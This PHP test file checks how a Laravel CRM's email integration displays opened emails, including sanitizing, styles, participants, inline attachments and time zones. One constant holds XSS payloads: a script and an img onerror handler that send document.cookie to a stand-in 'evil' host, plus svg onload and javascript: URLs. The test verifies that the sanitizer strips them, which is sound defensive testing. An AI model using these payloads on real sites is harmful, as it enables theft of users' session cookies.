<?php

declare(strict_types=1);

use App\Models\People;
use App\Models\User;
use Illuminate\Testing\TestResponse;
use Relaticle\EmailIntegration\Enums\EmailParticipantRole;
use Relaticle\EmailIntegration\Enums\EmailPrivacyTier;
use Relaticle\EmailIntegration\Http\Controllers\EmailController;
use Relaticle\EmailIntegration\Http\ViewModels\OpenedEmailViewModel;
use Relaticle\EmailIntegration\Models\ConnectedAccount;
use Relaticle\EmailIntegration\Models\Email;
use Relaticle\EmailIntegration\Models\EmailAttachment;
use Relaticle\EmailIntegration\Services\EmailPresenter;
use Relaticle\EmailIntegration\Support\EmailHtmlSanitizer;

mutates(Email::class, EmailHtmlSanitizer::class, EmailController::class, OpenedEmailViewModel::class, EmailPresenter::class);

beforeEach(function (): void {
    $this->owner = User::factory()->withWorkspace()->create();
    $this->workspace = $this->owner->currentWorkspace;

    $this->account = ConnectedAccount::withoutEvents(fn () => ConnectedAccount::factory()->create([
        'workspace_id' => $this->workspace->id,
        'user_id' => $this->owner->id,
    ]));

    $this->person = People::create([
        'workspace_id' => $this->workspace->id,
        'name' => 'Jane Doe',
        'creator_id' => $this->owner->id,
    ]);

    $this->actingAs($this->owner);
});

function makeEmailWithBody(string $html): Email
{
    /** @var Email $email */
    $email = Email::factory()->create([
        'workspace_id' => test()->workspace->id,
        'user_id' => test()->owner->id,
        'connected_account_id' => test()->account->getKey(),
        'privacy_tier' => EmailPrivacyTier::FULL,
    ]);

    $email->body()->create([
        'body_text' => 'plain text',
        'body_html' => $html,
    ]);

    test()->person->emails()->attach($email);

    return $email->fresh(['body', 'participants', 'labels', 'attachments']);
}

function makeEmailWithPlainText(string $text): Email
{
    /** @var Email $email */
    $email = Email::factory()->create([
        'workspace_id' => test()->workspace->id,
        'user_id' => test()->owner->id,
        'connected_account_id' => test()->account->getKey(),
        'privacy_tier' => EmailPrivacyTier::FULL,
    ]);

    $email->body()->create([
        'body_text' => $text,
        'body_html' => null,
    ]);

    test()->person->emails()->attach($email);

    return $email->fresh(['body', 'participants', 'labels', 'attachments']);
}

function openEmail(Email $email): TestResponse
{
    return test()->getJson(route('app.records.emails.show', ['workspace' => test()->workspace, 'records' => 'people', 'record' => test()->person, 'email' => $email]))->assertOk();
}

const MALICIOUS_BODY = '<p>hello <b>world</b></p>'
    .'<script>document.location="//evil/?c="+document.cookie</script>'
    .'<img src=x onerror="fetch(\'//evil/\'+document.cookie)">'
    .'<svg onload="alert(1)"></svg>'
    .'<a href="javascript:alert(2)">click</a>';

it('strips scripts, event handlers and javascript urls from the email view', function (): void {
    $email = makeEmailWithBody(MALICIOUS_BODY);

    expect(openEmail($email)->json('html'))
        ->toContain('hello')
        ->not->toContain('onerror', 'onload="alert', 'javascript:', 'document.cookie', '<script');
});

it('preserves inline styles and presentational attributes used by email layouts', function (): void {
    $email = makeEmailWithBody(
        '<table bgcolor="#eeeeee" width="600"><tr>'
        .'<td align="center" style="color:#ff0000;padding:10px">'
        .'<p class="lead" style="font-weight:bold">Styled</p>'
        .'</td></tr></table>'
    );

    expect(openEmail($email)->json('html'))
        ->toContain('bgcolor="#eeeeee"', 'style="color:#ff0000;padding:10px"', 'class="lead"', 'align="center"');
});

it('names who an email is from, to and copied to, and its category', function (): void {
    $email = makeEmailWithBody('<p>body</p>');

    $email->participants()->createMany([
        [
            'role' => EmailParticipantRole::FROM,
            'name' => 'Alice Sender',
            'email_address' => 'alice@example.test',
        ],
        [
            'role' => EmailParticipantRole::TO,
            'name' => 'Tara Recipient',
            'email_address' => 'tara@example.test',
        ],
        [
            'role' => EmailParticipantRole::CC,
            'name' => 'Cal Copy',
            'email_address' => 'cal@example.test',
        ],
    ]);

    $email->labels()->create([
        'source' => 'system',
        'label' => 'Sales',
    ]);

    $opened = openEmail($email)->json();

    expect($opened['people'])->toBe([
        ['label' => __('filament/pages/email-inbox.recipients.from'), 'people' => [['name' => 'Alice Sender', 'email' => 'alice@example.test']]],
        ['label' => __('filament/pages/email-inbox.recipients.to_heading'), 'people' => [['name' => 'Tara Recipient', 'email' => 'tara@example.test']]],
        ['label' => __('filament/pages/email-inbox.recipients.cc_heading'), 'people' => [['name' => 'Cal Copy', 'email' => 'cal@example.test']]],
    ])->and($opened['sender']['name'])->toBe('Alice Sender')
        ->and($opened['category'])->toBe('Sales');
});

it('shows only the address when a recipient has no distinct name', function (): void {
    $email = makeEmailWithBody('<p>body</p>');

    $email->participants()->createMany([
        [
            'role' => EmailParticipantRole::FROM,
            'name' => 'White Shark',
            'email_address' => 'white@example.test',
        ],
        [
            'role' => EmailParticipantRole::TO,
            'name' => null,
            'email_address' => 'zzz-private-leak@example.test',
        ],
    ]);

    expect(openEmail($email)->json('people.*.people.0'))->toBe([
        ['name' => 'White Shark', 'email' => 'white@example.test'],
        ['name' => null, 'email' => 'zzz-private-leak@example.test'],
    ]);
});

it('does not truncate email bodies larger than the sanitizer default input cap', function (): void {
    $body = '<p>START-MARKER</p>'
        .str_repeat('<p>filler paragraph to exceed the twenty kilobyte input cap</p>', 600)
        .'<p>END-MARKER-9F3A</p>';

    expect(strlen($body))->toBeGreaterThan(20_000);

    $email = makeEmailWithBody($body);

    expect(openEmail($email)->json('html'))->toContain('START-MARKER', 'END-MARKER-9F3A');
});

it('wraps sanitized email html in a scriptless dark-mode preview document', function (): void {
    $html = EmailHtmlSanitizer::sanitize('<p style="color:#111111;background:#ffffff">Body</p>');

    expect($html)
        ->toContain('<meta name="color-scheme" content="light dark">')
        ->toContain('@media (prefers-color-scheme: dark)')
        ->toContain('background: transparent')
        ->toContain('padding: 0')
        ->toContain('background-color: transparent !important')
        ->toContain('<p style="color:#111111;background:#ffffff">Body</p>')
        ->not->toContain('<script');
});

it('rewrites cid image references to authorized inline attachment urls', function (): void {
    $email = makeEmailWithBody('<p><img src="cid:logo@example.test"></p>');
    $attachment = EmailAttachment::factory()->inline()->create([
        'email_id' => $email->getKey(),
        'content_id' => 'logo@example.test',
    ]);

    $html = EmailHtmlSanitizer::sanitize($email->body?->body_html, collect([$attachment]));

    expect($html)
        ->toContain(route('email-attachments.inline', ['attachment' => $attachment->getKey()]))
        ->not->toContain('cid:logo@example.test');
});

it('splits inline attachments and sanitizes body html from the email model', function (): void {
    $email = makeEmailWithBody('<p><img src="cid:logo@example.test"></p>');
    $inlineAttachment = EmailAttachment::factory()->inline()->create([
        'email_id' => $email->getKey(),
        'content_id' => 'logo@example.test',
    ]);
    EmailAttachment::factory()->create([
        'email_id' => $email->getKey(),
        'filename' => 'invoice.pdf',
    ]);

    $email->load('attachments');

    expect($email->inlineAttachments())->toHaveCount(1)
        ->and($email->downloadAttachments())->toHaveCount(1)
        ->and($email->sanitizedBodyHtml())
        ->toContain(route('email-attachments.inline', ['attachment' => $inlineAttachment->getKey()]))
        ->not->toContain('cid:logo@example.test');
});

it('shows a body of plain text as text and no html', function (): void {
    $email = makeEmailWithPlainText('Please review the invoice by Friday.');

    openEmail($email)->assertJsonPath('text', 'Please review the invoice by Friday.')->assertJsonPath('html', null);
});

it('shows the time an email was sent in the time zone of the viewer', function (): void {
    $this->owner->forceFill(['timezone' => 'Asia/Yerevan'])->save();
    $email = makeEmailWithBody('<p>when</p>');
    $email->forceFill(['sent_at' => '2026-03-10 20:30:00'])->save();

    openEmail($email)->assertJsonPath('time', 'Mar 11, 2026 · 12:30 AM');
});
